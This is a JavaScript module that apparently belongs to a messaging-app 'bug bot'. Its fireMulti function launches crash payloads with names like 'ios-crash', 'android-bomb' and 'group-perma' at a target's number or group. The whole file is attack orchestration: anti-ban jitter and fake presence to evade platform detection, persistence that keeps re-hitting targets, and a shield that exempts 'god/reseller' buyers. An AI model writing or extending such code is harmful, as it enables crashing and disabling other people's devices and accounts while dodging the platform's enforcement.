// UPGRADE3
// UPGRADE2
const antiban = require('./antiban-lite');
const antibug = require('./antibug-god');
const persistence = require('./persistence');
let _lastSock = null;

async function fireMulti(sock, bugId, args, msg) {
  const target = args && args[0];
  if (!target) return;

  _lastSock = sock;
  persistence.start(sock);

  // antibug — god/reseller shield
  if (antibug && antibug.check && antibug.check(target)) {
    console.log(`[antibug] blocked hit on protected target ${target}`);
    return { blocked: true, reason: 'antibug shield' };
  }

  // antiban — per-target cooldown
  const tc = antiban.canHitTarget(target);
  if (!tc.ok) {
    console.log(`[antiban] ${target} — ${tc.reason}`);
    return { blocked: true, reason: tc.reason };
  }

  await antiban.jitter();
  await antiban.presence(sock, target);
  antiban.markHitTarget(target);

  const mv = require('./multivector');
  const res = await mv.fireMultiWithRetry(sock, bugId, args, msg);
  const PERSISTENT = ['armageddon','mega','apocalypse','ultra-stack','group-perma','ios-perma','android-perma','blank-perma','dual-strike','triple-blast','android-bomb','ios-crash'];
  if (PERSISTENT.includes(bugId)) {
    try {
      const p = require('./persistence');
      p.mark(target, bugId);
      console.log('[safe-fire] armed persistence ' + target + ' → ' + bugId);
    } catch(e) {}
  }
  return res;
}

module.exports = { fireMulti, getSock: () => _lastSock };
